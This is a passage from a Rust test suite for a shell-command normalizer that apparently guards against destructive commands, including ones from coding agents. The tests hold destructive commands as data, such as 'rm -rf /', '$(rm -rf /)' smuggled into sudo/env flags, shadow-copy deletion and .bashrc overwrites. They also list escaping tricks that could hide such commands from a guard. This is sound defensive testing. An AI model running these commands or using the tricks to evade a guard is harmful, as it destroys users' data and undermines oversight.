            "@'\u{00a0}\t\r\nIt's literal \u{2603}; Clear-Content hidden.txt\r\n'@";
        let single_command =
            format!("Write-Output {single_here_string}; Clear-Content visible.txt");
        assert_eq!(
            raw_token_snapshot(&single_command, ShellDialect::PowerShell),
            vec![
                (NormalizeTokenKind::Word, "Write-Output".to_string()),
                (NormalizeTokenKind::Word, single_here_string.to_string()),
                (NormalizeTokenKind::Separator, ";".to_string()),
                (NormalizeTokenKind::Word, "Clear-Content".to_string()),
                (NormalizeTokenKind::Word, "visible.txt".to_string()),
            ]
        );
        assert_eq!(
            crate::packs::split_command_segments_in_dialect(
                &single_command,
                ShellDialect::PowerShell,
            ),
            vec![
                format!("Write-Output {single_here_string}"),
                "Clear-Content visible.txt".to_string(),
            ]
        );

        let double_here_string = "@\"\nA \"quoted\" body; git branch --delete hidden\n\"@";
        let double_command = format!("Write-Output {double_here_string}; git branch -D visible");
        assert_eq!(
            raw_token_snapshot(&double_command, ShellDialect::PowerShell),
            vec![
                (NormalizeTokenKind::Word, "Write-Output".to_string()),
                (NormalizeTokenKind::Word, double_here_string.to_string()),
                (NormalizeTokenKind::Separator, ";".to_string()),
                (NormalizeTokenKind::Word, "git".to_string()),
                (NormalizeTokenKind::Word, "branch".to_string()),
                (NormalizeTokenKind::Word, "-D".to_string()),
                (NormalizeTokenKind::Word, "visible".to_string()),
            ]
        );
        assert_eq!(
            crate::packs::split_command_segments_in_dialect(
                &double_command,
                ShellDialect::PowerShell,
            ),
            vec![
                format!("Write-Output {double_here_string}"),
                "git branch -D visible".to_string(),
            ]
        );

        let assigned_here_string = "@'\nvalue's apostrophe\n'@";
        let assignment = format!("$value={assigned_here_string}; Clear-Content visible.txt");
        assert_eq!(
            raw_token_snapshot(&assignment, ShellDialect::PowerShell),
            vec![
                (
                    NormalizeTokenKind::Word,
                    format!("$value={assigned_here_string}"),
                ),
                (NormalizeTokenKind::Separator, ";".to_string()),
                (NormalizeTokenKind::Word, "Clear-Content".to_string()),
                (NormalizeTokenKind::Word, "visible.txt".to_string()),
            ]
        );
    }

    #[test]
    fn powershell_malformed_here_strings_remain_opaque() {
        let unterminated =
            "Write-Output @'\nit's still body\n  '@; Clear-Content must-not-split.txt";
        assert_eq!(
            raw_token_snapshot(unterminated, ShellDialect::PowerShell),
            vec![
                (NormalizeTokenKind::Word, "Write-Output".to_string()),
                (
                    NormalizeTokenKind::Word,
                    "@'\nit's still body\n  '@; Clear-Content must-not-split.txt".to_string(),
                ),
            ]
        );
        assert_eq!(
            crate::packs::split_command_segments_in_dialect(unterminated, ShellDialect::PowerShell,),
            vec![unterminated]
        );
    }

    #[test]
    fn powershell_here_string_detection_does_not_capture_other_at_forms() {
        for command in [
            "Write-Output @args; Clear-Content visible.txt",
            "Write-Output @(1, 2); git branch -D visible",
            "Write-Output @'same-line string'; Clear-Content visible.txt",
        ] {
            assert!(
                raw_token_snapshot(command, ShellDialect::PowerShell)
                    .iter()
                    .any(|(kind, text)| *kind == NormalizeTokenKind::Separator && text == ";"),
                "non-here-string @ form hid its following separator: {command:?}"
            );
        }
    }

    #[test]
    fn powershell_raw_tokenizer_honors_stop_parsing_until_newline() {
        let command = "git branch \"--%\" --delete \"feature name\" ; echo\r\nGet-Date; echo";
        assert_eq!(
            raw_token_snapshot(command, ShellDialect::PowerShell),
            vec![
                (NormalizeTokenKind::Word, "git".to_string()),
                (NormalizeTokenKind::Word, "branch".to_string()),
                (NormalizeTokenKind::Word, "\"--%\"".to_string()),
                (NormalizeTokenKind::Word, "--delete".to_string()),
                (NormalizeTokenKind::Word, "\"feature name\"".to_string()),
                (NormalizeTokenKind::Word, ";".to_string()),
                (NormalizeTokenKind::Word, "echo".to_string()),
                (NormalizeTokenKind::Separator, "\r\n".to_string()),
                (NormalizeTokenKind::Word, "Get-Date".to_string()),
                (NormalizeTokenKind::Separator, ";".to_string()),
                (NormalizeTokenKind::Word, "echo".to_string()),
            ]
        );
    }

    #[test]
    fn powershell_stop_parsing_treats_semicolon_as_literal_and_pipe_as_boundary() {
        for pipeline in ["|", "|&", "||"] {
            let command = format!(
                "git branch --% --delete \"feature;name|quoted\" ; literal {pipeline} echo ok"
            );
            assert_eq!(
                raw_token_snapshot(&command, ShellDialect::PowerShell),
                vec![
                    (NormalizeTokenKind::Word, "git".to_string()),
                    (NormalizeTokenKind::Word, "branch".to_string()),
                    (NormalizeTokenKind::Word, "--%".to_string()),
                    (NormalizeTokenKind::Word, "--delete".to_string()),
                    (
                        NormalizeTokenKind::Word,
                        "\"feature;name|quoted\"".to_string()
                    ),
                    (NormalizeTokenKind::Word, ";".to_string()),
                    (NormalizeTokenKind::Word, "literal".to_string()),
                    (NormalizeTokenKind::Separator, pipeline.to_string()),
                    (NormalizeTokenKind::Word, "echo".to_string()),
                    (NormalizeTokenKind::Word, "ok".to_string()),
                ],
                "pipeline boundary {pipeline:?}"
            );
        }
    }

    #[test]
    fn cmd_raw_tokenizer_keeps_caret_escaped_bytes_inside_words() {
        let command = "g^it branch -^d feature^ name foo^&bar & echo ^|literal g^\r\nit";
        assert_eq!(
            raw_token_snapshot(command, ShellDialect::Cmd),
            vec![
                (NormalizeTokenKind::Word, "g^it".to_string()),
                (NormalizeTokenKind::Word, "branch".to_string()),
                (NormalizeTokenKind::Word, "-^d".to_string()),
                (NormalizeTokenKind::Word, "feature^ name".to_string()),
                (NormalizeTokenKind::Word, "foo^&bar".to_string()),
                (NormalizeTokenKind::Separator, "&".to_string()),
                (NormalizeTokenKind::Word, "echo".to_string()),
                (NormalizeTokenKind::Word, "^|literal".to_string()),
                (NormalizeTokenKind::Word, "g^\r\nit".to_string()),
            ]
        );

        let boundary_continuation = "& ^\r\n rd /s /q C:\\src";
        assert_eq!(
            raw_token_snapshot(boundary_continuation, ShellDialect::Cmd),
            vec![
                (NormalizeTokenKind::Separator, "&".to_string()),
                (NormalizeTokenKind::Word, "rd".to_string()),
                (NormalizeTokenKind::Word, "/s".to_string()),
                (NormalizeTokenKind::Word, "/q".to_string()),
                (NormalizeTokenKind::Word, "C:\\src".to_string()),
            ]
        );
    }

    #[test]
    fn cmd_expansion_view_owns_variable_names_without_replacing_raw_view() {
        for executable in [
            "vssad%NAME WITH SPACES%min",
            "vssad^%NAME WITH SPACES%min",
            "vssad%NAME&WITH|PUNCTUATION%min",
            "vssad%NAME\\WITH\\SEPARATORS%min",
        ] {
            let command = format!("{executable} delete shadows /all");
            let expanded = tokenize_cmd_expansion_view(&command);
            assert_eq!(expanded.len(), 4, "{command}");
            assert_eq!(expanded[0].text(&command), Some(executable));
            assert!(
                expanded
                    .iter()
                    .all(|token| token.kind == NormalizeTokenKind::Word)
            );
        }
        let command = "echo %undefined & vssadmin delete shadows /all & tail%";
        assert!(
            tokenize_for_shell_dialect(command, ShellDialect::Cmd)
                .iter()
                .any(|token| {
                    token.kind == NormalizeTokenKind::Separator && token.text(command) == Some("&")
                }),
            "undefined percent references must keep their raw interpretation"
        );
        assert!(
            tokenize_cmd_expansion_view(command)
                .iter()
                .all(|token| { token.kind == NormalizeTokenKind::Word }),
            "the additive expansion view owns punctuation in a defined variable name"
        );
    }

    #[test]
    fn powershell_decoder_handles_bare_double_and_single_quoted_syntax() {
        let mut decoder = ShellTokenDecoder::new(ShellDialect::PowerShell);
        let cases = [
            ("git", "git"),
            (r#""git""#, "git"),
            ("'git'", "git"),
            ("g`it", "git"),
            (r#""g`it""#, "git"),
            ("'g`it'", "g`it"),
            ("--delete", "--delete"),
            (r#""--delete""#, "--delete"),
            ("'--delete'", "--delete"),
            ("--d`elete", "--delete"),
            (r#""--d`elete""#, "--delete"),
            ("'--d`elete'", "--d`elete"),
        ];

        for (raw, expected) in cases {
            assert_eq!(
                decoder.decode(raw, ShellTokenRole::Syntax).as_deref(),
                Some(expected),
                "PowerShell syntax token {raw:?}"
            );
        }
    }

    #[test]
    fn powershell_decoder_honors_continuations_and_stop_parsing() {
        let mut decoder = ShellTokenDecoder::new(ShellDialect::PowerShell);
        assert_eq!(
            decoder
                .decode("g`\r\nit", ShellTokenRole::Syntax)
                .as_deref(),
            Some("git")
        );
        assert_eq!(
            decoder
                .decode("--de`\nlete", ShellTokenRole::Syntax)
                .as_deref(),
            Some("--delete")
        );
        assert_eq!(
            decoder
                .decode("'--de`\r\nlete'", ShellTokenRole::Syntax)
                .as_deref(),
            Some("--de`\r\nlete")
        );

        assert_eq!(decoder.decode("--%", ShellTokenRole::Syntax), None);
        assert_eq!(
            decoder
                .decode("--delete", ShellTokenRole::Syntax)
                .as_deref(),
            Some("--delete"),
            "exact options after --% must remain visible to Git"
        );
        assert_eq!(
            decoder
                .decode("--d`elete", ShellTokenRole::Syntax)
                .as_deref(),
            Some("--d`elete"),
            "tokens after --% must remain literal"
        );

        for quoted_marker in [r#""--%""#, "'--%'"] {
            let mut quoted_decoder = ShellTokenDecoder::new(ShellDialect::PowerShell);
            assert_eq!(
                quoted_decoder.decode(quoted_marker, ShellTokenRole::Syntax),
                None,
                "PowerShell recognizes --% by decoded token value"
            );
            assert_eq!(
                quoted_decoder
                    .decode("g`it", ShellTokenRole::Syntax)
                    .as_deref(),
                Some("g`it"),
                "quoted --% must arm literal mode just like bare --%"
            );
        }
    }

    #[test]
    fn cmd_decoder_removes_one_unquoted_caret_layer() {
        let mut decoder = ShellTokenDecoder::new(ShellDialect::Cmd);
        let cases = [
            ("git", "git"),
            (r#""git""#, "git"),
            ("'git'", "'git'"),
            ("g^it", "git"),
            (r#""g^it""#, "g^it"),
            ("'g^it'", "'git'"),
            ("--delete", "--delete"),
            (r#""--delete""#, "--delete"),
            ("'--delete'", "'--delete'"),
            ("--d^elete", "--delete"),
            (r#""--d^elete""#, "--d^elete"),
            ("'--d^elete'", "'--delete'"),
            ("g^^it", "g^it"),
        ];

        for (raw, expected) in cases {
            assert_eq!(
                decoder.decode(raw, ShellTokenRole::Syntax).as_deref(),
                Some(expected),
                "Cmd syntax token {raw:?}"
            );
        }
    }

    #[test]
    fn shell_decoder_never_changes_data_tokens_or_arms_stop_parsing() {
        let data_tokens = [
            "g`it",
            r#""--d`elete""#,
            "'--d`elete'",
            "g^it",
            r#""--d^elete""#,
            "'--d^elete'",
            "--%",
        ];

        for dialect in [
            ShellDialect::Posix,
            ShellDialect::PowerShell,
            ShellDialect::Cmd,
            ShellDialect::Unknown,
        ] {
            let mut decoder = ShellTokenDecoder::new(dialect);
            for token in data_tokens {
                assert_eq!(
                    decoder.decode(token, ShellTokenRole::Data).as_deref(),
                    Some(token),
                    "{dialect:?} data token must be byte-preserving"
                );
            }
            if dialect == ShellDialect::PowerShell {
                assert_eq!(
                    decoder.decode("g`it", ShellTokenRole::Syntax).as_deref(),
                    Some("git"),
                    "a data-role --% must not arm literal mode"
                );
            }
        }
    }

    #[test]
    fn test_not_sudo_prefix() {
        let result = strip_wrapper_prefixes("sudoku play");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_env_simple() {
        let result = strip_wrapper_prefixes("env git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_env_with_assignment() {
        let result = strip_wrapper_prefixes("env GIT_DIR=.git git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_env_with_quoted_assignment() {
        let result = strip_wrapper_prefixes("env FOO=\"a b\" git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_env_assignment_with_backticks_preserved() {
        let result = strip_wrapper_prefixes("env FOO=`rm -rf /` git status");
        assert!(
            result.normalized.contains("rm -rf /"),
            "assignment with inline code should remain visible"
        );
    }

    #[test]
    fn test_env_assignment_with_single_quoted_backticks_skipped() {
        let result = strip_wrapper_prefixes("env FOO='`rm -rf /`' git status");
        assert_eq!(result.normalized, "git status");
    }

    #[test]
    fn test_env_alone() {
        let result = strip_wrapper_prefixes("env");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_command_wrapper() {
        let result = strip_wrapper_prefixes("command git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_command_wrapper_with_path() {
        let result = strip_wrapper_prefixes("/usr/bin/command git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_command_v_not_wrapper() {
        let result = strip_wrapper_prefixes("command -v git");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_command_v_with_path_not_wrapper() {
        let result = strip_wrapper_prefixes("/usr/bin/command -v git");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_command_pv_not_wrapper() {
        let result = strip_wrapper_prefixes("command -pv git");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_command_p_wrapper() {
        let result = strip_wrapper_prefixes("command -p git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_command_unknown_flag_does_not_strip() {
        let result = strip_wrapper_prefixes("command -x git reset --hard");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_command_unknown_long_flag_does_not_strip() {
        let result = strip_wrapper_prefixes("command --foo git reset --hard");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_backslash_git() {
        let result = strip_wrapper_prefixes("\\git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn execution_wrappers_strip_only_unambiguous_command_forms() {
        let cases = [
            ("exec git reset --hard", "git reset --hard"),
            ("exec -cl -a dcg git reset --hard", "git reset --hard"),
            ("nohup -- git reset --hard", "git reset --hard"),
            ("nohup git reset --hard", "git reset --hard"),
            ("time -p git reset --hard", "git reset --hard"),
            ("/usr/bin/time -v git reset --hard", "git reset --hard"),
            (
                "time --format=%E --output timing.txt git reset --hard",
                "git reset --hard",
            ),
            (
                "sudo env DCG=1 command exec nohup time git reset --hard",
                "git reset --hard",
            ),
        ];
        for (command, expected) in cases {
            assert_eq!(
                strip_wrapper_prefixes(command).normalized,
                expected,
                "{command}"
            );
        }

        for command in [
            "exec -x git reset --hard",
            "nohup --help git reset --hard",
            "time --help git reset --hard",
            "time --unknown git reset --hard",
        ] {
            assert!(
                !strip_wrapper_prefixes(command).was_normalized(),
                "{command}"
            );
        }
    }

    #[test]
    fn time_reads_attached_option_values_only_from_options() {
        // `-fFORMAT` and `-oFILE` carry their value. A wrapped program whose
        // second byte is `f` or `o` is still the program: it used to be skipped
        // as an option, so the word after it became the command. Synthetic
        // program names.
        let cases = [
            ("time zofftool shatter", "zofftool shatter"),
            ("time -p zofftool shatter", "zofftool shatter"),
            ("time /opt/bin/frobtool zap", "/opt/bin/frobtool zap"),
            ("time /fs/frobtool zap", "/fs/frobtool zap"),
            ("time -o t.txt zofftool shatter", "zofftool shatter"),
            ("time -ot.txt zofftool shatter", "zofftool shatter"),
            ("time -f%E zofftool shatter", "zofftool shatter"),
            ("time --output=t.txt zofftool shatter", "zofftool shatter"),
        ];
        for (command, expected) in cases {
            assert_eq!(
                strip_wrapper_prefixes(command).normalized,
                expected,
                "{command}"
            );
        }
    }

    #[test]
    fn timeout_and_chrt_never_take_an_option_word_as_the_duration_or_program() {
        // `timeout` clusters its flags getopt style, and the last letter of a
        // cluster may be `-k`/`-s`, whose value is the rest of the word or the
        // next word. Read as the DURATION, such a cluster made the real
        // duration the program. Synthetic program names.
        let stripped = [
            ("timeout -vk 5 10 zofftool shatter", "zofftool shatter"),
            ("timeout -vk5 10 zofftool shatter", "zofftool shatter"),
            ("timeout -fs KILL 10 zofftool shatter", "zofftool shatter"),
            ("timeout -pvsKILL 10 zofftool shatter", "zofftool shatter"),
            ("timeout -k 5 -v 10 zofftool shatter", "zofftool shatter"),
            ("timeout -- 10 zofftool shatter", "zofftool shatter"),
        ];
        for (command, expected) in stripped {
            assert_eq!(
                strip_wrapper_prefixes(command).normalized,
                expected,
                "{command}"
            );
        }
        // An option the parser does not model (a long-option abbreviation, an
        // unknown letter) is never the duration, and a word the priority slot
        // of `chrt` does not hold is never the program: the wrapper stays.
        for command in [
            "timeout --sig KILL 10 zofftool shatter",
            "timeout -x 10 zofftool shatter",
            "timeout -vx 10 zofftool shatter",
            "chrt -o --fi 0 zofftool shatter",
            "chrt --other -x zofftool shatter",
        ] {
            assert!(
                !strip_wrapper_prefixes(command).was_normalized(),
                "an option word was read as the duration or program: {command} -> {}",
                strip_wrapper_prefixes(command).normalized
            );
        }
    }

    #[test]
    fn wrapper_option_values_never_consume_redirections_issue_531() {
        let wrappers: &[(&str, &[&str])] = &[
            (
                "sudo",
                &[
                    "-u", "-g", "-h", "-p", "-C", "-r", "-U", "-D", "-t", "-a", "-T",
                ],
            ),
            (
                "env",
                &[
                    "-u",
                    "-P",
                    "-C",
                    "-f",
                    "-a",
                    "-S",
                    "--unset",
                    "--chdir",
                    "--file",
                    "--argv0",
                    "--ignore-signal",
                    "--split-string",
                ],
            ),
            ("exec", &["-a"]),
            ("xcrun", &["-sdk", "--sdk", "-toolchain", "--toolchain"]),
            ("time", &["-f", "--format", "-o", "--output"]),
            ("nice", &["-n", "--adjustment"]),
            ("ionice", &["-c", "--class", "-n", "--classdata"]),
            ("timeout", &["-k", "--kill-after", "-s", "--signal"]),
            (
                "stdbuf",
                &["-i", "--input", "-o", "--output", "-e", "--error"],
            ),
            (
                "chrt",
                &[
                    "-T",
                    "--sched-runtime",
                    "-P",
                    "--sched-period",
                    "-D",
                    "--sched-deadline",
                ],
            ),
            (
                "mise exec",
                &[
                    "-C",
                    "--cd",
                    "-E",
                    "--env",
                    "-j",
                    "--jobs",
                    "-P",
                    "--profile",
                    "--allow-net",
                ],
            ),
        ];
        for (wrapper, options) in wrappers {
            for option in *options {
                for redirect in [">", ">>", "2>", "&>", ">|", "<>"] {
                    let command =
                        format!("{wrapper} {option} {redirect} ~/.bashrc value 5 echo hi");
                    let normalized = strip_wrapper_prefixes(&command);
                    assert_eq!(normalized.normalized, command, "{command}");
                    assert!(
                        !normalized.was_normalized(),
                        "a shell redirect is never a wrapper's option value: {command}"
                    );
                }
            }
        }
    }

    #[test]
    fn attached_redirections_stay_in_wrapper_source_issue_531() {
        for command in [
            "nice -n 5>~/.bashrc echo hi",
            "nice -n5>~/.bashrc echo hi",
            "nice --adjustment=5>~/.bashrc echo hi",
            "sudo -u root>~/.bashrc echo hi",
            "sudo -uroot>~/.bashrc echo hi",
            "sudo -p'password '>~/.bashrc echo hi",
            "env -u FOO>~/.bashrc echo hi",
            "env -uFOO>~/.bashrc echo hi",
            "env --unset=FOO>~/.bashrc echo hi",
            "env --unset='FOO '>~/.bashrc echo hi",
            "exec -a name>>~/.bashrc echo hi",
            "time --format=%e>~/.bashrc echo hi",
            "timeout 5>~/.bashrc echo hi",
            "stdbuf -oL&>~/.bashrc echo hi",
            "chrt -r 5>~/.bashrc echo hi",
            "mise exec --cd=/tmp>~/.bashrc -- echo hi",
            "FOO=value>~/.bashrc echo hi",
        ] {
            let normalized = strip_wrapper_prefixes(command);
            assert_eq!(normalized.normalized, command, "{command}");
            assert!(!normalized.was_normalized(), "{command}");
        }

        // An outer wrapper may still be removed, but no layer may discard
        // the shell action from the remaining command.
        for command in [
            "sudo nice -n > ~/.bashrc 5 echo hi",
            "env nice -n > ~/.bashrc 5 echo hi",
            "X=1 nice -n > ~/.bashrc 5 echo hi",
            "env FOO=value>~/.bashrc echo hi",
        ] {
            assert!(
                strip_wrapper_prefixes(command).normalized.contains('>'),
                "nested normalization erased the redirect: {command}"
            );
        }
    }

    #[test]
    fn quoted_redirect_operators_in_wrapper_values_remain_literal_issue_531() {
        for (command, expected) in [
            ("nice -n 5 git reset --hard", "git reset --hard"),
            ("nice -n 5 echo hi", "echo hi"),
            ("sudo -p 'password > ' git status", "git status"),
            ("sudo -p'password > ' git status", "git status"),
            (r"sudo -p password\> git status", "git status"),
            ("env -C '/tmp/a>b' git status", "git status"),
            ("env --chdir='/tmp/a > b' git status", "git status"),
            ("exec -a '>' git status", "git status"),
            ("exec -a \"2>\" git status", "git status"),
            ("time -f '>%e' git status", "git status"),
            ("FOO='>' git status", "git status"),
            ("nice -n 5 echo hi > /tmp/out", "echo hi > /tmp/out"),
        ] {
            assert_eq!(
                strip_wrapper_prefixes(command).normalized,
                expected,
                "quoted/escaped operators are argument data: {command}"
            );
        }
    }

    #[test]
    fn test_sudo_env_chain() {
        let result = strip_wrapper_prefixes("sudo env GIT_DIR=.git git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
        assert_eq!(result.stripped_wrappers.len(), 2);
    }

    #[test]
    fn test_env_split_string_handling() {
        // env -S treats the argument as a script/command line.
        // We parse the -S argument to extract the command and strip the wrapper.
        let result = strip_wrapper_prefixes("env -S \"git reset --hard\"");

        // Should be normalized
        assert!(result.was_normalized());
        assert_eq!(result.normalized, "git reset --hard");
        assert_eq!(result.stripped_wrappers.len(), 1);
        assert_eq!(result.stripped_wrappers[0].wrapper_type, "env");
        assert_eq!(
            result.stripped_wrappers[0].stripped_text,
            "env -S \"git reset --hard\""
        );
    }

    #[test]
    fn test_env_split_string_long_option() {
        let result = strip_wrapper_prefixes("env --split-string \"git reset --hard\"");
        assert!(result.was_normalized());
        assert_eq!(result.normalized, "git reset --hard");
        assert_eq!(result.stripped_wrappers[0].wrapper_type, "env");
    }

    #[test]
    fn test_env_chdir_long_option() {
        let result = strip_wrapper_prefixes("env --chdir /tmp git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn env_sudo_flag_value_with_substitution_is_not_stripped() {
        let dangerous = [
            "env -C /tmp/$(rm -rf /) git status",
            "env -u $(rm -rf /) git status",
            "env --chdir /tmp/$(rm -rf /) git status",
            "env -C/tmp/$(reboot) git status",
            "env --chdir=$(reboot) git status",
            "env -C `rm -rf /` git status",
            "env -C <(rm -rf /) git status",
            "sudo -D /tmp/$(rm -rf /) git status",
            "sudo -u $(rm -rf /) git status",
            "sudo -D/tmp/$(reboot) git status",
            "sudo -u `id` git status",
        ];
        for cmd in dangerous {
            let result = strip_wrapper_prefixes(cmd);
            assert!(
                !result
                    .stripped_wrappers
                    .iter()
                    .any(|w| matches!(w.wrapper_type, "env" | "sudo")),
                "env/sudo wrapper with a substitution in a flag value must NOT be stripped: {cmd} -> {:?}",
                result.normalized
            );
        }
    }

    #[test]
    fn quoted_windows_path_with_backslashes_is_not_mangled() {
        for cmd in [
            r#""C:/Program Files/Git/bin/git.exe" reset --hard"#,
            r#""C:\Program Files\Git\bin\git.exe" reset --hard"#,
        ] {
            let normalized = normalize_command(cmd);
            assert!(
                !normalized.contains("bingit"),
                "quoted path was mangled (bin+git glued): {cmd} -> {normalized}"
            );
            assert!(
                normalized.contains("git reset --hard"),
                "git must remain a matchable word: {cmd} -> {normalized}"
            );
        }
    }

    #[test]
    fn env_sudo_benign_flag_value_still_strips() {
        for (cmd, expected) in [
            ("env -C /tmp git reset --hard", "git reset --hard"),
            ("env --chdir=/tmp git reset --hard", "git reset --hard"),
            ("env -u FOO git reset --hard", "git reset --hard"),
            ("sudo -u root git reset --hard", "git reset --hard"),
            ("sudo -D /tmp git reset --hard", "git reset --hard"),
            ("sudo -uroot git reset --hard", "git reset --hard"),
        ] {
            let result = strip_wrapper_prefixes(cmd);
            assert!(
                result.was_normalized(),
                "should strip benign wrapper: {cmd}"
            );
            assert_eq!(result.normalized, expected, "for {cmd}");
        }
    }

    #[test]
    fn wrapper_filesystem_context_tracks_cwd_home_and_environment_changes() {
        for command in [
            "sudo psql -X -f safe.sql",
            "sudo -D /elsewhere -u other psql -X -f safe.sql",
            "command /usr/bin/env -C /elsewhere psql -X -f safe.sql",
            "env -C/elsewhere psql -X -f safe.sql",
            "env -vC '/another directory' psql -X -f safe.sql",
            "env --chdir=/elsewhere psql -X -f safe.sql",
            "env --chdir /elsewhere psql -X -f safe.sql",
            "env HOME=/elsewhere psql -c 'SELECT 1'",
            "HOME=/elsewhere command psql -c 'SELECT 1'",
            "env -- HOME=/elsewhere psql -c 'SELECT 1'",
            "env USERPROFILE=/elsewhere psql -c 'SELECT 1'",
            "env -i psql -c 'SELECT 1'",
            "env --ignore-environment psql -c 'SELECT 1'",
            "env -u HOME psql -c 'SELECT 1'",
            "env -uHOMEPATH psql -c 'SELECT 1'",
            "env --unset=HOMEDRIVE psql -c 'SELECT 1'",
            "env --unset 'HOME' psql -c 'SELECT 1'",
            "env -u PSQLRC psql -c 'SELECT 1'",
            "env -u \"$NAME\" psql -c 'SELECT 1'",
            "env -u H* psql -c 'SELECT 1'",
            "env -f environment.txt psql -c 'SELECT 1'",
            "env --file=environment.txt psql -c 'SELECT 1'",
            "exec -c psql -c 'SELECT 1'",
            "exec -lc -a label psql -c 'SELECT 1'",
            "exec -ca label psql -c 'SELECT 1'",
            "env --ignore-signal -C /elsewhere psql -X -f safe.sql",
            "mise exec -- psql -c 'SELECT 1'",
        ] {
            assert!(wrapper_changes_filesystem_context(command), "{command}");
        }
    }

    #[test]
    fn wrapper_filesystem_context_respects_option_operands_and_command_boundaries() {
        for command in [
            "psql -X -c 'SELECT 1'",
            "printf '%s' 'env -C /elsewhere HOME=/elsewhere sudo'",
            "command psql -X -c 'SELECT 1'",
            "nice -n 5 psql -X -c 'SELECT 1'",
            "env LABEL=value psql -X -f safe.sql",
            "env LABEL='HOME=/elsewhere' psql -X -f safe.sql",
            "env '$HOME'=value psql -X -f safe.sql",
            "env PSQLRC=safe.psql psql -c 'SELECT 1'",
            "PSQLRC=safe.psql psql -c 'SELECT 1'",
            "env -u LABEL psql -X -f safe.sql",
            "env -u -C psql -X -f safe.sql",
            "env -u--chdir psql -X -f safe.sql",
            "env --unset=-C psql -X -f safe.sql",
            "env -a -C psql -X -f safe.sql",
            "env --argv0 HOME psql -X -f safe.sql",
            "env --ignore-signal=-C psql -X -f safe.sql",
            "env -u '$HOME' psql -X -f safe.sql",
            "env -- psql -X -c '--chdir=/elsewhere'",
            "env -- -C /elsewhere psql -X -f safe.sql",
            "env LABEL=value psql -X -c 'HOME=/elsewhere'",
            "exec -l psql -X -c 'SELECT 1'",
            "exec -a -c psql -X -c 'SELECT 1'",
            "exec -- psql -X -c 'SELECT 1'",
            "mise list --current",
        ] {
            assert!(!wrapper_changes_filesystem_context(command), "{command}");
        }
    }

    #[test]
    fn wrapper_filesystem_context_bounds_split_string_analysis_without_new_normalization() {
        for command in [
            "env -S '-C /elsewhere psql -X -f safe.sql'",
            "env --split-string='HOME=/elsewhere psql -c SELECT'",
            "env -S '-u LABEL env -C /elsewhere psql -X -f safe.sql'",
            "env -S 'exec -c psql -c SELECT'",
            "env -S '--unknown-option psql -X -f safe.sql'",
        ] {
            assert!(wrapper_changes_filesystem_context(command), "{command}");
        }
        for command in [
            "env -S 'psql -X -f safe.sql'",
            "env -S '-u LABEL psql -X -f safe.sql'",
            "env -S '-a -C psql -X -f safe.sql'",
            "env -S '-- psql -X -c --chdir=/elsewhere'",
        ] {
            assert!(!wrapper_changes_filesystem_context(command), "{command}");
        }
        assert_eq!(
            strip_wrapper_prefixes("env -S '-C /elsewhere psql -X -f safe.sql'").normalized,
            "-C /elsewhere psql -X -f safe.sql",
            "context observation must not add a new normalization rule"
        );
        let beyond_wrapper_limit = format!("{}psql -X -f safe.sql", "command ".repeat(40));
        assert!(wrapper_changes_filesystem_context(&beyond_wrapper_limit));
    }

    #[test]
    fn test_env_unknown_long_option_not_stripped() {
        let result = strip_wrapper_prefixes("env --not-a-real-flag git reset --hard");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_empty_command() {
        let result = strip_wrapper_prefixes("");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_no_wrappers() {
        let result = strip_wrapper_prefixes("git status");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_sudo_with_shell_flag() {
        // -s runs user's shell; command is passed via -c
        let result = strip_wrapper_prefixes("sudo -s git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
        assert_eq!(result.stripped_wrappers[0].wrapper_type, "sudo");
    }

    #[test]
    fn test_sudo_shell_alone() {
        // sudo -s alone (no command) should not be stripped
        let result = strip_wrapper_prefixes("sudo -s");
        assert!(!result.was_normalized());
    }

    #[test]
    fn test_sudo_with_bell_flag() {
        // -B rings bell on password prompt
        let result = strip_wrapper_prefixes("sudo -B git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_sudo_with_chdir() {
        // -D changes directory before running command
        let result = strip_wrapper_prefixes("sudo -D /tmp git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_sudo_with_type() {
        // -t changes SELinux type
        let result = strip_wrapper_prefixes("sudo -t unconfined_t git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_sudo_combined_shell_flags() {
        // Combined flags including -s
        let result = strip_wrapper_prefixes("sudo -EBs git reset --hard");
        assert_eq!(result.normalized, "git reset --hard");
    }

    #[test]
    fn test_dequote_preserves_rm_quoted_paths() {
        assert_eq!(
            dequote_segment_command_words(r#"rm -rf "/tmp/foo""#).as_ref(),
            r#"rm -rf "/tmp/foo""#
        );
        assert_eq!(
            dequote_segment_command_words(r#"rm -r -f "$TMPDIR/foo""#).as_ref(),
            r#"rm -r -f "$TMPDIR/foo""#
        );
    }

    #[test]
    fn test_dequote_normalizes_git_quoted_subcommand() {
        assert_eq!(
            dequote_segment_command_words(r#"git "reset" --hard"#).as_ref(),
            "git reset --hard"
        );
    }

    #[test]
    fn dcg_global_option_syntax_is_decoded_without_promoting_agent_data() {
        for dialect in [ShellDialect::Posix, ShellDialect::PowerShell] {
            for (command, expected) in [
                (
                    "dcg --a'gent'=codex --ro'bot' uninstall",
                    "dcg --agent=codex --robot uninstall",
                ),
                (
                    "dcg --agent co'dex' --robot uninstall",
                    "dcg --agent codex --robot uninstall",
                ),
                (
